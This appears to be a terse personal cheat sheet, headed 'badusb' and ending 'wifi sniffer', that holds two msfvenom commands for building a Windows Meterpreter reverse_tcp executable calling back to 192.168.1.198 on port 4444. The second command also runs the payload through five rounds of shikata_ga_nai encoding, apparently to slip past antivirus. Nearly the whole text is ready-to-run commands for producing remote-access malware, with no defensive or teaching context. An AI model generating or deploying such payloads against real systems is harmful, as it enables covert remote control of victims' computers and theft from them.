badusb

msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.198 LPORT=4444 -f exe -o test.exe

msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.198 LPORT=4444 \
-f exe -e x86/shikata_ga_nai -i 5 -o test_encoded.exe

wifi sniffer